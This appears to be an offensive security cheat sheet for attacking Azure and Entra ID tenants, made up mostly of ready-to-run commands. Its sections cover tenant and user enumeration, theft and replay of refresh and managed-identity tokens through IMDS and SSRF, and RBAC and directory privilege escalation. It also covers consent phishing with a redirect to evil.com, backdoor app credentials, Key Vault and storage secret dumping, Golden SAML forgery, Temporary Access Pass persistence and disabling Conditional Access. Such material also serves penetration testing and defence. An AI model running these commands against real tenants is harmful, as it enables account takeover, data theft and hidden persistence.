---
title: "Azure Security Cheat Sheet: Tokens, Managed Identities and RBAC"
description: >-
  Azure assessment commands for tenant discovery, access tokens, managed identities, RBAC, AzureHound collection, app consent and lateral movement.
icon: cloud-sun
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Azure Attacks

## Azure Attacks — Cheat Sheet

{% hint style="info" %}
**What are Azure Attacks?**

Azure attack paths connect Entra identities, managed identities and resource permissions. A weak trust relationship or overly broad role can let one identity reach resources beyond its intended scope; directory privileges and Azure RBAC must be assessed separately.
{% endhint %}

Commands use the Azure CLI identity and its current subscription. Replace uppercase identifiers with your resource names. Entra directory permissions and Azure resource roles are separate.

<details open>

<summary>Recon &amp; Tenant Enumeration</summary>

{% code title="No auth required" overflow="wrap" %}
```bash
curl -s 'https://login.microsoftonline.com/getuserrealm.srf?login=victim@target.com&xml=1'
```
{% endcode %}

{% code title="OIDC metadata — leaks the tenant ID (GUID) in token/authorization endpoints" overflow="wrap" %}
```bash
curl -s 'https://login.microsoftonline.com/target.com/.well-known/openid-configuration'
```
{% endcode %}

{% code title="Tenant brand name, federation status, and auth URL for the domain" overflow="wrap" %}
```bash
curl -s 'https://login.microsoftonline.com/getuserrealm.srf?login=test@target.com' | jq
```
{% endcode %}

{% code title="AADInternals outsider recon — full unauthenticated tenant footprint" overflow="wrap" %}
```powershell
Invoke-AADIntReconAsOutsider -DomainName target.com | Format-Table
# AADInternals: lists all verified domains, tenant ID, MX/SPF, DesktopSSO
```
{% endcode %}

{% code title="Email/user enumeration against login.microsoftonline.com" overflow="wrap" %}
```text
o365creeper.py -f emails.txt -o valid.txt
# Validates which emails exist in the tenant (user enumeration)
```
{% endcode %}

{% code title="Authenticated: confirm current tenant, subscription, and identity" overflow="wrap" %}
```bash
az account show
az account tenant list
az ad signed-in-user show
```
{% endcode %}

{% code title="Enumerate users, groups, and every RBAC role assignment in scope" overflow="wrap" %}
```bash
az ad user list --query '[].{u:userPrincipalName,id:id}' -o table
az ad group list -o table
az role assignment list --all -o table
```
{% endcode %}

</details>

<details open>

<summary>Token Theft &amp; Refresh Token Abuse</summary>

{% code title="Azure CLI token cache on disk — exfiltrate for offline reuse from anywhere" overflow="wrap" %}
```bash
ls ~/.azure/  # accessTokens.json (legacy), msal_token_cache.bin
dir %USERPROFILE%\.azure\msal_token_cache.bin
```
{% endcode %}

{% code title="Requires local admin / SYSTEM" overflow="wrap" %}
```text
# Windows: dump Primary Refresh Token (PRT) cookie
mimikatz # sekurlsa::cloudap
ROADtoken.exe   # produces x-ms-RefreshTokenCredential cookie
```
{% endcode %}

{% code title="FOCI family refresh tokens are interchangeable across first-party clients — pivot to Graph, ARM, Key Vault" overflow="wrap" %}
```bash
# Trade a refresh token for an access token for a new resource:
curl -s -X POST 'https://login.microsoftonline.com/<tenant>/oauth2/v2.0/token' \
  -d 'grant_type=refresh_token' \
  -d 'client_id=1b730954-1685-4b74-9bfd-dac224a7b894' \
  -d 'refresh_token=<RT>' \
  -d 'scope=https://graph.microsoft.com/.default offline_access'
```
{% endcode %}

{% code title="ROADtools (roadtx): acquire and refresh tokens for any Azure resource" overflow="wrap" %}
```text
roadtx gettokens -u user@target.com -p 'Password!' -r msgraph
roadtx gettokens --refresh-token <RT> -r azurerm  # swap resource
```
{% endcode %}

{% code title="Use the JWT decoder tool" overflow="wrap" %}
```text
# Decode a stolen JWT to read scp/roles/aud claims:
# aud = audience (target API), scp = delegated scopes, roles = app perms
# Check 'amr' for MFA (pwd, mfa) and 'tid' for tenant
```
{% endcode %}

{% code title="Replay a stolen Graph access token with the Microsoft Graph PowerShell SDK" overflow="wrap" %}
```text
Connect-MgGraph -AccessToken (ConvertTo-SecureString '<JWT>' -AsPlainText -Force)
Get-MgContext  # confirm scopes
```
{% endcode %}

{% code title="Authenticate as a service principal whose secret/cert you recovered" overflow="wrap" %}
```bash
az login --service-principal -u <appId> -p <secret_or_cert> --tenant <tid>
az login --identity   # if on a VM with a managed identity
```
{% endcode %}

</details>

<details open>

<summary>Managed Identity (IMDS) Abuse</summary>

{% code title="From SSRF or RCE on a VM" overflow="wrap" %}
```bash
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/instance?api-version=2021-02-01' | jq
```
{% endcode %}

{% code title="Managed Identity token for ARM — control any resource the identity can reach" overflow="wrap" %}
```bash
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
```
{% endcode %}

{% code title="Managed Identity token for Key Vault — then read every secret/key/cert" overflow="wrap" %}
```bash
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net'
```
{% endcode %}

{% code title="Managed Identity token for Microsoft Graph — read directory if app roles allow" overflow="wrap" %}
```bash
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com'
```
{% endcode %}

{% code title="Pick a specific user-assigned managed identity when several are attached" overflow="wrap" %}
```bash
# User-assigned identity: specify which one
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/&client_id=<UAMI_clientId>'
```
{% endcode %}

{% code title="App Service / Azure Functions MSI — uses IDENTITY_ENDPOINT + secret header, ideal for SSRF" overflow="wrap" %}
```bash
# App Service / Functions use a different endpoint + header secret:
curl -s -H "X-IDENTITY-HEADER: $IDENTITY_HEADER" \
  "$IDENTITY_ENDPOINT?resource=https://management.azure.com/&api-version=2019-08-01"
```
{% endcode %}

{% code title="Use the stolen MSI token against ARM to enumerate subscriptions and resources" overflow="wrap" %}
```text
TOKEN=$(curl -s -H 'Metadata: true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" \
  'https://management.azure.com/subscriptions?api-version=2020-01-01'
```
{% endcode %}

</details>

<details open>

<summary>Role / RBAC &amp; Privilege Escalation</summary>

{% code title="What can this principal do? Owner/Contributor/User Access Administrator are the prizes" overflow="wrap" %}
```bash
az role assignment list --assignee <objectId> --all -o table
az role definition list --query "[?roleName=='Owner']"
```
{% endcode %}

{% code title="Classic Azure RBAC escalation" overflow="wrap" %}
```bash
# User Access Administrator → grant yourself Owner:
az role assignment create --assignee <yourId> \
  --role Owner --scope /subscriptions/<subId>
```
{% endcode %}

{% code title="Contributor → execute on a VM and steal a more-privileged managed identity token" overflow="wrap" %}
```bash
# Contributor can't assign roles but CAN run code as resource MIs:
az vm run-command invoke -g <rg> -n <vm> \
  --command-id RunShellScript --scripts 'curl ...IMDS...'
```
{% endcode %}

{% code title="Automation Accounts run with their own identity — hijack a runbook for code exec" overflow="wrap" %}
```bash
# Automation Account / Runbook abuse:
az automation runbook list -g <rg> --automation-account-name <aa>
# Edit/publish a runbook to run as the AA's Run As / managed identity
```
{% endcode %}

{% code title="Dangerous Graph app permissions that lead straight to Global Admin" overflow="wrap" %}
```text
# Entra (directory) role escalation via abusable app permission:
# RoleManagement.ReadWrite.Directory → assign Global Admin
# AppRoleAssignment.ReadWrite.All → grant yourself any Graph app role
```
{% endcode %}

{% code title="Owner of a role-assignable group? Add yourself, inherit its directory role" overflow="wrap" %}
```bash
# Add yourself to a Privileged Role-eligible group / activate PIM:
az rest --method POST \
  --url 'https://graph.microsoft.com/v1.0/groups/<gid>/members/$ref' \
  --body '{"@odata.id":"https://graph.microsoft.com/v1.0/directoryObjects/<yourId>"}'
```
{% endcode %}

{% code title="Account takeover by password reset when you hold a password-admin role" overflow="wrap" %}
```bash
# Reset another user's password via Graph (needs UserAdmin/Helpdesk):
az rest --method POST \
  --url 'https://graph.microsoft.com/v1.0/users/<id>/authentication/methods/<mid>/resetPassword' \
  --body '{"newPassword":"Sup3r!Pass"}'
```
{% endcode %}

</details>

<details open>

<summary>AzureHound &amp; BloodHound Collection</summary>

{% code title="AzureHound: collect tenant graph (users, groups, apps, roles, VMs) with creds" overflow="wrap" %}
```text
azurehound -u user@target.com -p 'Password!' \
  list --tenant <tid> -o output.json
```
{% endcode %}

{% code title="AzureHound with a stolen refresh token or access token — no password needed" overflow="wrap" %}
```text
azurehound -r <refresh_token> list --tenant <tid> -o output.json
azurehound -j <jwt_access_token> list --tenant <tid> -o output.json
```
{% endcode %}

{% code title="Scope collection to Azure Resource Manager only, or Entra (AAD) only" overflow="wrap" %}
```text
azurehound list az-rm --tenant <tid> -r <RT>
azurehound list az-ad --tenant <tid> -r <RT>
```
{% endcode %}

{% code title="Cypher: shortest path from a controlled user to tenant-level control" overflow="wrap" %}
```text
# Import output.json into BloodHound, then query attack paths:
MATCH p=shortestPath((u:AZUser)-[r*1..]->(t:AZTenant)) RETURN p
```
{% endcode %}

{% code title="Find escalation edges (AZAddMembers, AZOwns, AZUserAccessAdministrator) from your principal" overflow="wrap" %}
```text
MATCH (u {name:'YOU@TARGET.COM'})-[r:AZAddMembers|AZOwns|AZUserAccessAdministrator*1..]->(g) RETURN g
```
{% endcode %}

{% code title="Who holds Global Admin / Privileged Role Admin — the crown-jewel targets" overflow="wrap" %}
```text
MATCH p=(n)-[:AZGlobalAdmin|AZPrivilegedRoleAdmin]->(:AZTenant) RETURN p
```
{% endcode %}

</details>

<details open>

<summary>Illicit Consent &amp; App Registration Abuse</summary>

{% code title="Consent phishing" overflow="wrap" %}
```text
https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=<EVIL_APP>&response_type=code&redirect_uri=https://evil.com/cb&scope=offline_access%20Mail.Read%20Files.Read.All%20User.Read
```
{% endcode %}

{% code title="Target an admin so a single click grants tenant-wide delegated access" overflow="wrap" %}
```text
# Multi-tenant app that requests delegated scopes; if admin consents,
# the grant covers the whole tenant ('Consent on behalf of your organization')
```
{% endcode %}

{% code title="Register a malicious app + service principal as a backdoor identity" overflow="wrap" %}
```bash
az ad app create --display-name 'Helpdesk Sync' \
  --required-resource-accesses @perms.json
az ad sp create --id <appId>
```
{% endcode %}

{% code title="Backdoor a legitimate app/SP with an extra client secret — survives password resets" overflow="wrap" %}
```bash
# Add a hidden credential to an existing (trusted) app for persistence:
az ad app credential reset --id <appId> --append
az ad sp credential reset --id <spId> --append
```
{% endcode %}

{% code title="Enumerate OAuth2 permission grants and app role assignments to find abusable apps" overflow="wrap" %}
```powershell
# Hunt existing risky grants in the tenant:
Get-MgOauth2PermissionGrant -All | ? { $_.Scope -match 'Mail|Files|Directory' }
Get-MgServicePrincipalAppRoleAssignment -ServicePrincipalId <id>
```
{% endcode %}

{% code title="Add a federated credential so an external OIDC issuer (e.g. GitHub Actions) can mint tokens as the app" overflow="wrap" %}
```bash
# Federated credential / workload identity backdoor (no secret on disk):
az ad app federated-credential create --id <appId> \
  --parameters '{"name":"gh","issuer":"https://token.actions.githubusercontent.com","subject":"repo:org/repo:ref:refs/heads/main","audiences":["api://AzureADTokenExchange"]}'
```
{% endcode %}

</details>

<details open>

<summary>Post-Exploitation &amp; Lateral Movement</summary>

{% code title="List and read every Key Vault secret your token can reach — DB creds, API keys, certs" overflow="wrap" %}
```text
TOKEN=$(az account get-access-token --resource https://vault.azure.net --query accessToken -o tsv)
curl -s -H "Authorization: Bearer $TOKEN" 'https://<vault>.vault.azure.net/secrets?api-version=7.4' | jq
```
{% endcode %}

{% code title="Dump storage account keys, then read/exfiltrate blob containers" overflow="wrap" %}
```bash
az storage account keys list -n <acct> -g <rg>
az storage blob list --account-name <acct> -c <container> --account-key <key>
```
{% endcode %}

{% code title="Run arbitrary commands on VMs as SYSTEM/root via the RunCommand extension" overflow="wrap" %}
```bash
az vm run-command invoke -g <rg> -n <vm> \
  --command-id RunShellScript --scripts 'id; cat /etc/shadow'
az vm run-command invoke -g <rg> -n <vm> \
  --command-id RunPowerShellScript --scripts 'whoami /all'
```
{% endcode %}

{% code title="Cloud-to-ground pivot" overflow="wrap" %}
```text
# Cloud → on-prem: dump Entra Connect sync account creds
mimikatz # adsync
AADInternals: Get-AADIntSyncCredentials  # MSOL_ account = DCSync rights
```
{% endcode %}

{% code title="Golden SAML: steal the ADFS/federation signing cert, mint tokens for any federated user" overflow="wrap" %}
```text
# Forge a SAML token to impersonate any user (Golden SAML):
New-AADIntSAMLToken -ImmutableID <id> -PfxFileName ADFS_signing.pfx -Issuer 'http://sts.target.com/adfs/services/trust'
```
{% endcode %}

{% code title="Plant a Temporary Access Pass as a stealthy, MFA-satisfying backdoor credential" overflow="wrap" %}
```powershell
# Persistence: register a rogue device or add a TAP
Get-MgUserAuthenticationTemporaryAccessPassMethod -UserId <id>
New-MgUserAuthenticationTemporaryAccessPassMethod -UserId <id> -BodyParameter @{ lifetimeInMinutes=480 }
```
{% endcode %}

{% code title="Turn off a Conditional Access policy to drop MFA/location enforcement for follow-on access" overflow="wrap" %}
```text
# Disable / weaken Conditional Access (needs Global/Security Admin):
Update-MgIdentityConditionalAccessPolicy -ConditionalAccessPolicyId <id> -State disabled
```
{% endcode %}

</details>
